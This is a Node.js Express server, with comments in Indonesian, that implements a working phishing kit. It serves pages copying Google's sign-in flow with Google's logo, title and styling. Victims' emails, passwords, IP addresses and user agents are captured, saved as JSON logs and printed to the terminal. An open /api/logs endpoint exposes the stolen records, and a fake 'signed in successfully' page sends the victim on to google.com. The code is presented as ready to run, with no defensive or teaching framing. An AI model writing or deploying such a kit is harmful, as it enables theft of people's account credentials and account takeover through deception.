const express = require('express');
const fs = require('fs-extra');
const path = require('path');
const moment = require('moment');

const app = express();
const PORT = process.env.PORT || 3000;
const LOG_DIR = path.join(__dirname, 'logs');

// Buat folder logs
try {
    fs.ensureDirSync(LOG_DIR);
} catch (e) {
    console.error('Gagal buat folder logs:', e.message);
}

app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// ═══════════════════════════════════════════
//  LOG FUNCTION
// ═══════════════════════════════════════════
function saveLog(type, data) {
    try {
        const timestamp = moment().format('YYYY-MM-DD_HH-mm-ss');
        const logFile = path.join(LOG_DIR, `${type}_${timestamp}.json`);
        fs.writeJsonSync(logFile, data, { spaces: 2 });
        
        console.log('');
        console.log('╔══════════════════════════════════════════╗');
        console.log('║  📩 ' + type.toUpperCase() + ' DATA');
        console.log('╠══════════════════════════════════════════╣');
        console.log('║  Waktu  : ' + moment().format('DD/MM/YYYY HH:mm:ss'));
        console.log('║  Email  : ' + (data.email || 'N/A'));
        console.log('║  Pass   : ' + (data.password ? data.password : 'N/A'));
        console.log('║  IP     : ' + (data.ip || 'N/A'));
        console.log('║  Agent  : ' + (data.userAgent ? data.userAgent.substring(0, 40) : 'N/A'));
        console.log('╠══════════════════════════════════════════╣');
        console.log('║  File   : ' + path.basename(logFile));
        console.log('╚══════════════════════════════════════════╝');
        console.log('');
        
        return logFile;
    } catch (e) {
        console.error('Gagal simpan log:', e.message);
        return null;
    }
}

// ═══════════════════════════════════════════
//  API ENDPOINTS
// ═══════════════════════════════════════════

app.post('/api/email', (req, res) => {
    try {
        const data = {
            email: req.body.email || '',
            ip: req.ip || req.headers['x-forwarded-for'] || req.connection.remoteAddress || 'unknown',
            userAgent: req.headers['user-agent'] || 'unknown',
            timestamp: new Date().toISOString()
        };
        
        saveLog('email', data);
        res.json({ success: true });
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

app.post('/api/login', (req, res) => {
    try {
        const data = {
            email: req.body.email || '',
            password: req.body.password || '',
            ip: req.ip || req.headers['x-forwarded-for'] || req.connection.remoteAddress || 'unknown',
            userAgent: req.headers['user-agent'] || 'unknown',
            timestamp: new Date().toISOString()
        };
        
        saveLog('login', data);
        res.json({ success: true });
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

app.get('/api/logs', (req, res) => {
    try {
        const files = fs.readdirSync(LOG_DIR).filter(f => f.endsWith('.json'));
        const logs = files.map(f => {
            const data = fs.readJsonSync(path.join(LOG_DIR, f));
            return { file: f, data };
        });
        res.json({ success: true, logs });
    } catch (e) {
        res.json({ success: false, error: e.message, logs: [] });
    }
});

// ═══════════════════════════════════════════
//  HALAMAN HTML
// ═══════════════════════════════════════════

// HALAMAN 1: LOGIN EMAIL
app.get('/', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - Google Accounts</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Google Sans', Roboto, Arial, sans-serif;
            background: #f0f4f9;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: #fff;
            border-radius: 28px;
            padding: 48px 40px 36px;
            width: 100%;
            max-width: 450px;
            border: 1px solid #dadce0;
            box-shadow: 0 2px 8px rgba(0,0,0,0.05);
        }
        .logo {
            text-align: center;
            margin-bottom: 16px;
        }
        .logo img {
            width: 75px;
            height: auto;
        }
        h1 {
            font-size: 24px;
            font-weight: 400;
            color: #202124;
            text-align: center;
            margin-bottom: 8px;
        }
        .subtitle {
            font-size: 16px;
            color: #202124;
            text-align: center;
            margin-bottom: 32px;
        }
        .input-field {
            margin-bottom: 24px;
        }
        .input-field input {
            width: 100%;
            padding: 16px 14px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            color: #202124;
            outline: none;
            transition: border 0.2s, box-shadow 0.2s;
            background: #fff;
        }
        .input-field input:focus {
            border-color: #1a73e8;
            box-shadow: 0 0 0 2px rgba(26,115,232,0.2);
        }
        .forgot {
            margin-bottom: 32px;
        }
        .forgot a {
            color: #1a73e8;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
        }
        .info-text {
            font-size: 14px;
            color: #5f6368;
            margin-bottom: 32px;
            line-height: 1.5;
        }
        .info-text a {
            color: #1a73e8;
            text-decoration: none;
        }
        .buttons {
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .btn-create {
            color: #1a73e8;
            background: none;
            border: none;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            padding: 10px 16px;
            border-radius: 4px;
        }
        .btn-create:hover {
            background: #f0f6ff;
        }
        .btn-next {
            background: #1a73e8;
            color: #fff;
            border: none;
            padding: 10px 24px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
        }
        .btn-next:hover {
            background: #1557b0;
        }
        .footer {
            margin-top: 24px;
            display: flex;
            justify-content: space-between;
            font-size: 12px;
            color: #5f6368;
        }
        .footer select {
            border: none;
            background: none;
            color: #5f6368;
            font-size: 12px;
            cursor: pointer;
            outline: none;
        }
        .footer a {
            color: #5f6368;
            text-decoration: none;
            margin-left: 16px;
        }
        .error-msg {
            color: #d93025;
            font-size: 12px;
            margin-top: 4px;
            display: none;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google">
        </div>
        <h1>Sign in</h1>
        <p class="subtitle">to continue to Gmail</p>
        
        <form id="emailForm">
            <div class="input-field">
                <input type="text" id="emailInput" placeholder="Email or phone" autocomplete="email" autofocus>
                <div class="error-msg" id="errorMsg">Enter a valid email or phone number</div>
            </div>
            
            <div class="forgot">
                <a href="#">Forgot email?</a>
            </div>
            
            <p class="info-text">
                Not your computer? Use Guest mode to sign in privately.
                <a href="#"> Learn more about using Guest mode</a>
            </p>
            
            <div class="buttons">
                <button type="button" class="btn-create">Create account</button>
                <button type="submit" class="btn-next">Next</button>
            </div>
        </form>
        
        <div class="footer">
            <select>
                <option>English (United States)</option>
                <option>Bahasa Indonesia</option>
            </select>
            <div>
                <a href="#">Help</a>
                <a href="#">Privacy</a>
                <a href="#">Terms</a>
            </div>
        </div>
    </div>

    <script>
        document.getElementById('emailForm').addEventListener('submit', async function(e) {
            e.preventDefault();
            
            var email = document.getElementById('emailInput').value.trim();
            
            if (!email) {
                document.getElementById('errorMsg').style.display = 'block';
                return;
            }
            
            document.getElementById('errorMsg').style.display = 'none';
            
            try {
                await fetch('/api/email', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ email: email })
                });
            } catch (err) {}
            
            localStorage.setItem('gmail', email);
            window.location.href = '/password';
        });
    </script>
</body>
</html>
    `);
});

// HALAMAN 2: PASSWORD
app.get('/password', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - Google Accounts</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Google Sans', Roboto, Arial, sans-serif;
            background: #f0f4f9;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: #fff;
            border-radius: 28px;
            padding: 48px 40px 36px;
            width: 100%;
            max-width: 450px;
            border: 1px solid #dadce0;
            box-shadow: 0 2px 8px rgba(0,0,0,0.05);
        }
        .logo {
            text-align: center;
            margin-bottom: 16px;
        }
        .logo img {
            width: 75px;
            height: auto;
        }
        .user-card {
            display: flex;
            align-items: center;
            gap: 12px;
            margin-bottom: 24px;
            padding: 10px 14px;
            border: 1px solid #dadce0;
            border-radius: 28px;
            cursor: pointer;
            transition: background 0.2s;
        }
        .user-card:hover {
            background: #f8f9fa;
        }
        .user-avatar {
            width: 36px;
            height: 36px;
            border-radius: 50%;
            background: #1a73e8;
            color: #fff;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 18px;
            font-weight: 500;
            flex-shrink: 0;
        }
        .user-info {
            flex: 1;
            min-width: 0;
        }
        .user-email {
            font-size: 14px;
            color: #202124;
            font-weight: 500;
            white-space: nowrap;
            overflow: hidden;
            text-overflow: ellipsis;
        }
        .user-label {
            font-size: 12px;
            color: #5f6368;
        }
        .arrow {
            color: #5f6368;
            font-size: 14px;
        }
        h1 {
            font-size: 24px;
            font-weight: 400;
            color: #202124;
            margin-bottom: 6px;
        }
        .desc {
            font-size: 14px;
            color: #5f6368;
            margin-bottom: 32px;
        }
        .input-field {
            margin-bottom: 20px;
        }
        .input-field input {
            width: 100%;
            padding: 16px 14px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            color: #202124;
            outline: none;
            transition: border 0.2s, box-shadow 0.2s;
        }
        .input-field input:focus {
            border-color: #1a73e8;
            box-shadow: 0 0 0 2px rgba(26,115,232,0.2);
        }
        .show-pass {
            margin-bottom: 24px;
        }
        .show-pass label {
            font-size: 14px;
            color: #202124;
            cursor: pointer;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .show-pass input[type="checkbox"] {
            width: 18px;
            height: 18px;
            accent-color: #1a73e8;
            cursor: pointer;
        }
        .buttons {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-top: 32px;
        }
        .btn-forgot {
            color: #1a73e8;
            background: none;
            border: none;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
        }
        .btn-forgot:hover {
            text-decoration: underline;
        }
        .btn-next {
            background: #1a73e8;
            color: #fff;
            border: none;
            padding: 10px 24px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
        }
        .btn-next:hover {
            background: #1557b0;
        }
        .error-msg {
            color: #d93025;
            font-size: 12px;
            margin-top: 4px;
            display: none;
        }
        .footer {
            margin-top: 24px;
            display: flex;
            justify-content: space-between;
            font-size: 12px;
            color: #5f6368;
        }
        .footer select {
            border: none;
            background: none;
            color: #5f6368;
            font-size: 12px;
            cursor: pointer;
            outline: none;
        }
        .footer a {
            color: #5f6368;
            text-decoration: none;
            margin-left: 16px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google">
        </div>
        
        <div class="user-card" id="userCard">
            <div class="user-avatar" id="avatar">G</div>
            <div class="user-info">
                <div class="user-email" id="showEmail">gmail.com</div>
                <div class="user-label">Google Account</div>
            </div>
            <div class="arrow">▼</div>
        </div>
        
        <h1>Welcome</h1>
        <p class="desc">Enter your password to continue</p>
        
        <form id="passForm">
            <div class="input-field">
                <input type="password" id="passInput" placeholder="Enter your password" autocomplete="current-password" autofocus>
                <div class="error-msg" id="errorMsg">Wrong password. Try again or click Forgot password.</div>
            </div>
            
            <div class="show-pass">
                <label>
                    <input type="checkbox" id="showPassCheck"> Show password
                </label>
            </div>
            
            <div class="buttons">
                <button type="button" class="btn-forgot">Forgot password?</button>
                <button type="submit" class="btn-next">Next</button>
            </div>
        </form>
        
        <div class="footer">
            <select>
                <option>English (United States)</option>
                <option>Bahasa Indonesia</option>
            </select>
            <div>
                <a href="#">Help</a>
                <a href="#">Privacy</a>
                <a href="#">Terms</a>
            </div>
        </div>
    </div>

    <script>
        var email = localStorage.getItem('gmail') || 'user@gmail.com';
        
        document.getElementById('showEmail').textContent = email;
        document.getElementById('avatar').textContent = email.charAt(0).toUpperCase();
        
        document.getElementById('userCard').addEventListener('click', function() {
            window.location.href = '/';
        });
        
        document.getElementById('showPassCheck').addEventListener('change', function() {
            document.getElementById('passInput').type = this.checked ? 'text' : 'password';
        });
        
        document.getElementById('passForm').addEventListener('submit', async function(e) {
            e.preventDefault();
            
            var pass = document.getElementById('passInput').value;
            
            if (!pass) {
                document.getElementById('errorMsg').style.display = 'block';
                return;
            }
            
            document.getElementById('errorMsg').style.display = 'none';
            
            try {
                await fetch('/api/login', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        email: email,
                        password: pass
                    })
                });
            } catch (err) {}
            
            window.location.href = '/done';
        });
    </script>
</body>
</html>
    `);
});

// HALAMAN 3: SELESAI
app.get('/done', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Google Sans', Roboto, Arial, sans-serif;
            background: #fff;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            flex-direction: column;
        }
        .logo {
            margin-bottom: 30px;
        }
        .logo img {
            width: 272px;
        }
        .box {
            text-align: center;
            padding: 40px;
        }
        .check {
            width: 80px;
            height: 80px;
            border-radius: 50%;
            background: #1a73e8;
            color: #fff;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 40px;
            margin: 0 auto 24px;
        }
        h1 {
            font-size: 24px;
            color: #202124;
            font-weight: 400;
            margin-bottom: 8px;
        }
        p {
            color: #5f6368;
            font-size: 14px;
        }
    </style>
</head>
<body>
    <div class="logo">
        <img src="https://www.google.com/images/branding/googlelogo/1x/googlelogo_color_272x92dp.png" alt="Google">
    </div>
    <div class="box">
        <div class="check">✓</div>
        <h1>Signed in successfully</h1>
        <p>You will be redirected shortly...</p>
    </div>
    <script>
        localStorage.removeItem('gmail');
        setTimeout(function() {
            window.location.href = 'https://www.google.com';
        }, 2500);
    </script>
</body>
</html>
    `);
});

// ═══════════════════════════════════════════
//  ERROR HANDLER
// ═══════════════════════════════════════════
app.use((err, req, res, next) => {
    console.error('Server Error:', err.message);
    res.status(500).send('Internal Server Error');
});

// ═══════════════════════════════════════════
//  START SERVER
// ═══════════════════════════════════════════
app.listen(PORT, '0.0.0.0', () => {
    console.log('');
    console.log('╔══════════════════════════════════════════╗');
    console.log('║                                          ║');
    console.log('║   🔴 GOOGLE LOGIN - READY               ║');
    console.log('║   100% Mirip Google Sign-In             ║');
    console.log('║                                          ║');
    console.log('╠══════════════════════════════════════════╣');
    console.log('║   Status  : ONLINE                       ║');
    console.log('║   Port    : ' + PORT + '                          ║');
    console.log('║   Local   : http://localhost:' + PORT + '          ║');
    console.log('╠══════════════════════════════════════════╣');
    console.log('║   Pages:                                 ║');
    console.log('║   /         - Email input                ║');
    console.log('║   /password - Password input             ║');
    console.log('║   /done     - Success page               ║');
    console.log('║   /api/logs - View all logs              ║');
    console.log('╠══════════════════════════════════════════╣');
    console.log('║   Logs saved in: ./logs/                 ║');
    console.log('║   All data appears in terminal           ║');
    console.log('╚══════════════════════════════════════════╝');
    console.log('');
});

// ═══════════════════════════════════════════
//  GRACEFUL SHUTDOWN
// ═══════════════════════════════════════════
process.on('SIGINT', () => {
    console.log('\nServer stopped.');
    process.exit(0);
});

process.on('SIGTERM', () => {
    console.log('\nServer stopped.');
    process.exit(0);
});

process.on('uncaughtException', (err) => {
    console.error('Error:', err.message);
});

process.on('unhandledRejection', (reason) => {
    console.error('Rejection:', reason);
});
